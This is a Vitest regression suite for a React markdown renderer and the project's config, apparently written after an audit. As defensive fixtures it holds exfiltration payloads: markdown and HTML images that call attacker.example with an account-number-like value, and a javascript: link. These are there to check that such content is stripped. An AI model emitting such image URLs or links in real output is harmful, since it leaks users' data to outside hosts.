import fs from 'node:fs';
import path from 'node:path';
import React from 'react';
import { describe, it, expect } from 'vitest';
import { render } from '@testing-library/react';
import { MarkdownRenderer } from '../ui/shared/components/MarkdownRenderer';

describe('Claude 5.5 Opus Audit Regressions (A3, A8, A11)', () => {
    it('A3: MarkdownRenderer strips external markdown images and unsafe protocols', () => {
        const malicious = [
            '# Copilot Answer',
            'Exfil attempt: ![leak](https://attacker.example/?d=ES9121000418450200051332)',
            'HTML img: <img src="https://attacker.example/pixel.gif" />',
            'Unsafe link: [click me](javascript:alert(1))',
            'Safe link: [Nexus Docs](https://example.com/docs)',
        ].join('\n\n');

        const { container } = render(<MarkdownRenderer content={malicious} />);
        expect(container.querySelectorAll('img')).toHaveLength(0);

        const links = Array.from(container.querySelectorAll('a'));
        for (const a of links) {
            expect(a.getAttribute('href') || '').not.toMatch(/^javascript:/i);
        }
        const safeLink = links.find(a => a.getAttribute('href') === 'https://example.com/docs');
        expect(safeLink).toBeTruthy();
        expect(safeLink?.getAttribute('rel')).toContain('noopener');
    });

    it('A3: index.html enforces Content-Security-Policy blocking remote img-src', () => {
        const html = fs.readFileSync(path.resolve(process.cwd(), 'index.html'), 'utf-8');
        expect(html).toContain('http-equiv="Content-Security-Policy"');
        expect(html).toContain("img-src 'self' data:");
    });

    it('A11: ProcessStudioPage contains zero fabricated npv_3yr * 2.1 fallback', () => {
        const src = fs.readFileSync(
            path.resolve(process.cwd(), 'src/ui/studio/ProcessStudioPage.tsx'),
            'utf-8'
        );
        expect(src).not.toContain('* 2.1');
        expect(src).toContain('nexus-sow-dialog');
        expect(src).toContain('previewSow');
    });

    it('A8: GitHub Actions CI workflow exists and checks ruff, pytest, eslint, vitest, and build', () => {
        const ci = fs.readFileSync(
            path.resolve(process.cwd(), '.github/workflows/ci.yml'),
            'utf-8'
        );
        expect(ci).toContain('ruff check app tests');
        expect(ci).toContain('pytest -v');
        expect(ci).toContain('npm run typecheck');
        expect(ci).toContain('npm run lint');
        expect(ci).toContain('npm run test');
        expect(ci).toContain('npm run build');
    });
});
